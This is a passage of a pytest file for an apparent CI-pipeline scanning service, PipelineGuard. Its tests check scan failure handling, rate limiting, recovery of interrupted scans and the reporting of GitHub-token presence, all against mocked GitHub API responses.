            headers=CSRF,
            json={
                "pipeline_id": "pipe-edge-ci",
                "name": "Edge CI",
                "repository": "https://github.com/acme/edge-repo",
                "branch": "v1.0",
            },
        )
        assert r.status_code == 201
        evts = client.get("/api/events", params={"pipeline_id": "pipe-edge-ci"}).json()
        assert len(evts) >= 1
        assert any(e["source"] == "ci-adapter" and e["file_path"] == ".gitlab-ci.yml" for e in evts)

        # Trigger 1: oversized fails cleanly
        mode["kind"] = "oversized"
        assert client.post("/api/pipelines/pipe-edge-ci/scan", headers=CSRF).status_code == 202
        assert client.get("/api/pipelines/pipe-edge-ci").json()["last_scan_status"] == "failed"

        # Trigger 2: redirect refused cleanly
        mode["kind"] = "redirect"
        assert client.post("/api/pipelines/pipe-edge-ci/scan", headers=CSRF).status_code == 202
        p_after = client.get("/api/pipelines/pipe-edge-ci").json()
        assert p_after["last_scan_status"] == "failed"
        assert "redirect" in (p_after["last_scan_error"] or "").lower()

        # Trigger 3: exceeds PIPELINEGUARD_SCAN_RATE_LIMIT=2 -> 429
        limited = client.post("/api/pipelines/pipe-edge-ci/scan", headers=CSRF)
        assert limited.status_code == 429
    finally:
        client.close()
        engine.dispose()


def test_robustness_2a_stale_scans_recovered_on_startup_and_rescan_allowed(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """2a: Startup marks queued/running scans interrupted by restart as failed and allows rescan."""
    import app.main as main_mod
    from sqlalchemy.orm import sessionmaker

    password = secrets.token_urlsafe(24)
    scanner_token = secrets.token_urlsafe(32)
    for k, v in {
        "PIPELINEGUARD_ENV": "production",
        "PIPELINEGUARD_LOOPBACK_ACCESS": "false",
        "PIPELINEGUARD_SERVE_DASHBOARD": "false",
        "PIPELINEGUARD_ALLOWED_HOSTS": "console.example.test",
        "PIPELINEGUARD_ALLOWED_ORIGINS": ORIGIN,
        "PIPELINEGUARD_JWT_SECRET": secrets.token_urlsafe(32),
        "PIPELINEGUARD_DASHBOARD_USERNAME": "operator",
        "PIPELINEGUARD_DASHBOARD_PASSWORD_HASH": hash_password(password),
        "PIPELINEGUARD_SCANNER_API_TOKEN": scanner_token,
        "DATABASE_URL": "postgresql+psycopg2://test:test@127.0.0.1:5432/pipelineguard_test",
        "PIPELINEGUARD_DEMO_MODE": "false",
        "PIPELINEGUARD_SCAN_ON_CONNECT": "true",
    }.items():
        monkeypatch.setenv(k, v)
    get_settings.cache_clear()

    engine = create_engine("sqlite://", connect_args={"check_same_thread": False}, poolclass=StaticPool)
    Base.metadata.create_all(engine)
    pg_session = sessionmaker(autocommit=False, autoflush=False, bind=engine)
    monkeypatch.setattr(main_mod, "engine", engine)

    with Session(engine) as s:
        s.add_all(
            [
                Pipeline(
                    pipeline_id="pipe-stale-queued",
                    name="Stale Queued",
                    repository="https://github.com/acme/clean-repo",
                    branch="main",
                    last_scan_status="queued",
                    is_demo=False,
                ),
                Pipeline(
                    pipeline_id="pipe-stale-running",
                    name="Stale Running",
                    repository="https://github.com/acme/clean-repo",
                    branch="main",
                    last_scan_status="running",
                    is_demo=False,
                ),
            ]
        )
        s.commit()

    sha_clean = hashlib.sha1(b"recovered").hexdigest()

    def handler(request: httpx.Request) -> httpx.Response:
        path = request.url.path
        if path == "/repos/acme/clean-repo":
            return httpx.Response(200, json={"default_branch": "main", "private": False})
        if path == "/repos/acme/clean-repo/branches/main":
            return httpx.Response(200, json={"name": "main", "commit": {"sha": sha_clean}})
        if path == "/repos/acme/clean-repo/contents/.github/workflows":
            return httpx.Response(200, json=[{"type": "file", "name": "ci.yml"}])
        if path == "/repos/acme/clean-repo/contents/.github/workflows/ci.yml":
            return httpx.Response(200, json=_b64(CLEAN_WORKFLOW))
        return httpx.Response(404, json={"message": "Not Found"})

    app = main_mod.create_app()

    def test_db():
        with pg_session() as session:
            yield session

    app.dependency_overrides[get_db] = test_db
    set_scan_transport_for_tests(httpx.MockTransport(handler))
    try:
        with TestClient(app, base_url=ORIGIN, client=("127.0.0.1", 40000)) as client:
            _login(client, password)
            p_q = client.get("/api/pipelines/pipe-stale-queued").json()
            p_r = client.get("/api/pipelines/pipe-stale-running").json()
            assert p_q["last_scan_status"] == "failed"
            assert "interrupted by restart" in (p_q["last_scan_error"] or "").lower()
            assert p_r["last_scan_status"] == "failed"
            assert "interrupted by restart" in (p_r["last_scan_error"] or "").lower()

            rescan = client.post("/api/pipelines/pipe-stale-running/scan", headers=CSRF)
            assert rescan.status_code == 202
            done_pipe = client.get("/api/pipelines/pipe-stale-running").json()
            assert done_pipe["last_scan_status"] == "done"
            assert done_pipe["last_scan_ref"] == sha_clean
            assert done_pipe["last_scan_error"] is None
    finally:
        get_settings.cache_clear()
        engine.dispose()


def test_robustness_2b_scan_all_sequential_and_stops_cleanly_on_429(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """2b: Scan All scans scannable GitHub pipelines sequentially and stops cleanly on HTTP 429."""
    client, engine, password, _ = _make_client(
        monkeypatch,
        extra_env={
            "PIPELINEGUARD_SCAN_ON_CONNECT": "false",
            "PIPELINEGUARD_SCAN_ALL_DELAY_SECONDS": "0",
        },
    )
    sha1 = hashlib.sha1(b"repo1").hexdigest()
    sha2 = hashlib.sha1(b"repo2").hexdigest()
    seen_calls: list[str] = []
    rate_limit_repo2 = {"enabled": False}

    def handler(request: httpx.Request) -> httpx.Response:
        path = request.url.path
        seen_calls.append(path)
        if "/repos/acme/repo-one" in path:
            if path == "/repos/acme/repo-one":
                return httpx.Response(200, json={"default_branch": "main", "private": False})
            if path == "/repos/acme/repo-one/branches/main":
                return httpx.Response(200, json={"name": "main", "commit": {"sha": sha1}})
            if path == "/repos/acme/repo-one/contents/.github/workflows":
                return httpx.Response(200, json=[{"type": "file", "name": "ci.yml"}])
            if path == "/repos/acme/repo-one/contents/.github/workflows/ci.yml":
                return httpx.Response(200, json=_b64(CLEAN_WORKFLOW))
        if "/repos/acme/repo-two" in path:
            if rate_limit_repo2["enabled"]:
                return httpx.Response(429, headers={"X-RateLimit-Remaining": "0"})
            if path == "/repos/acme/repo-two":
                return httpx.Response(200, json={"default_branch": "main", "private": False})
            if path == "/repos/acme/repo-two/branches/main":
                return httpx.Response(200, json={"name": "main", "commit": {"sha": sha2}})
            if path == "/repos/acme/repo-two/contents/.github/workflows":
                return httpx.Response(200, json=[{"type": "file", "name": "pr.yml"}])
            if path == "/repos/acme/repo-two/contents/.github/workflows/pr.yml":
                return httpx.Response(200, json=_b64(VULN_WORKFLOW_V1))
        if "/repos/acme/repo-three" in path:
            if path == "/repos/acme/repo-three":
                return httpx.Response(200, json={"default_branch": "main", "private": False})
            if path == "/repos/acme/repo-three/branches/main":
                return httpx.Response(200, json={"name": "main", "commit": {"sha": sha1}})
            if path == "/repos/acme/repo-three/contents/.github/workflows":
                return httpx.Response(404, json={"message": "Not Found"})
        return httpx.Response(404, json={"message": "Not Found"})

    set_scan_transport_for_tests(httpx.MockTransport(handler))
    try:
        _login(client, password)
        for pid, url in [
            ("pipe-one", "https://github.com/acme/repo-one"),
            ("pipe-two", "https://github.com/acme/repo-two"),
            ("pipe-three", "https://github.com/acme/repo-three"),
            ("pipe-manual", None),
        ]:
            res = client.post(
                "/api/pipelines",
                headers=CSRF,
                json={"pipeline_id": pid, "name": pid, "repository": url, "branch": "main"},
            )
            assert res.status_code == 201
            assert res.json()["last_scan_status"] == "never"

        # Batch 1: scans 3 eligible repos sequentially and skips manual repo
        b1 = client.post("/api/pipelines/scan-all", headers=CSRF)
        assert b1.status_code == 202
        b1_json = b1.json()
        assert b1_json["queued_count"] == 3
        assert b1_json["skipped_count"] == 1
        assert client.get("/api/pipelines/pipe-one").json()["last_scan_status"] == "done"
        assert client.get("/api/pipelines/pipe-two").json()["last_scan_status"] == "done"
        assert client.get("/api/pipelines/pipe-three").json()["last_scan_status"] == "done"
        assert len(client.get("/api/events", params={"pipeline_id": "pipe-two"}).json()) >= 1
        assert client.get("/api/pipelines/pipe-manual").json()["last_scan_status"] == "never"

        # Batch 2: repo-two hits HTTP 429 -> stops cleanly before repo-three is ever queried
        seen_calls.clear()
        rate_limit_repo2["enabled"] = True
        b2 = client.post("/api/pipelines/scan-all", headers=CSRF)
        assert b2.status_code == 202
        assert any("/repo-two" in p for p in seen_calls)
        assert not any("/repo-three" in p for p in seen_calls)

        p2 = client.get("/api/pipelines/pipe-two").json()
        p3 = client.get("/api/pipelines/pipe-three").json()
        assert p2["last_scan_status"] == "failed"
        assert "429" in (p2["last_scan_error"] or "")
        assert p3["last_scan_status"] == "failed"
        assert "stopped scan all cleanly" in (p3["last_scan_error"] or "").lower()
    finally:
        client.close()
        engine.dispose()


def test_robustness_2c_scan_config_detects_missing_and_present_github_token(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """2c: /api/pipelines/scan-config accurately reports GITHUB_TOKEN presence without exposing secret."""
    secret_pat = "github_pat_example_redacted_value_0001"
    monkeypatch.delenv("GITHUB_TOKEN", raising=False)
    client, engine, password, _ = _make_client(
        monkeypatch, extra_env={"PIPELINEGUARD_SCAN_ON_CONNECT": "false"}
    )
    try:
        _login(client, password)
        client.post(
            "/api/pipelines",
            headers=CSRF,
            json={
                "pipeline_id": "pipe-unscanned-one",
                "name": "Unscanned One",
                "repository": "https://github.com/acme/repo-one",
                "branch": "main",
            },
        )
        cfg_missing = client.get("/api/pipelines/scan-config")
        assert cfg_missing.status_code == 200
        body_missing = cfg_missing.json()
        assert body_missing["github_token_configured"] is False
        assert body_missing["unauthenticated_limit_per_hour"] == 60
        assert body_missing["unscanned_count"] == 1

        monkeypatch.setenv("GITHUB_TOKEN", secret_pat)
        cfg_present = client.get("/api/pipelines/scan-config")
        assert cfg_present.status_code == 200
        raw_text = cfg_present.text
        assert secret_pat not in raw_text
        assert cfg_present.json()["github_token_configured"] is True
    finally:
        client.close()
        engine.dispose()
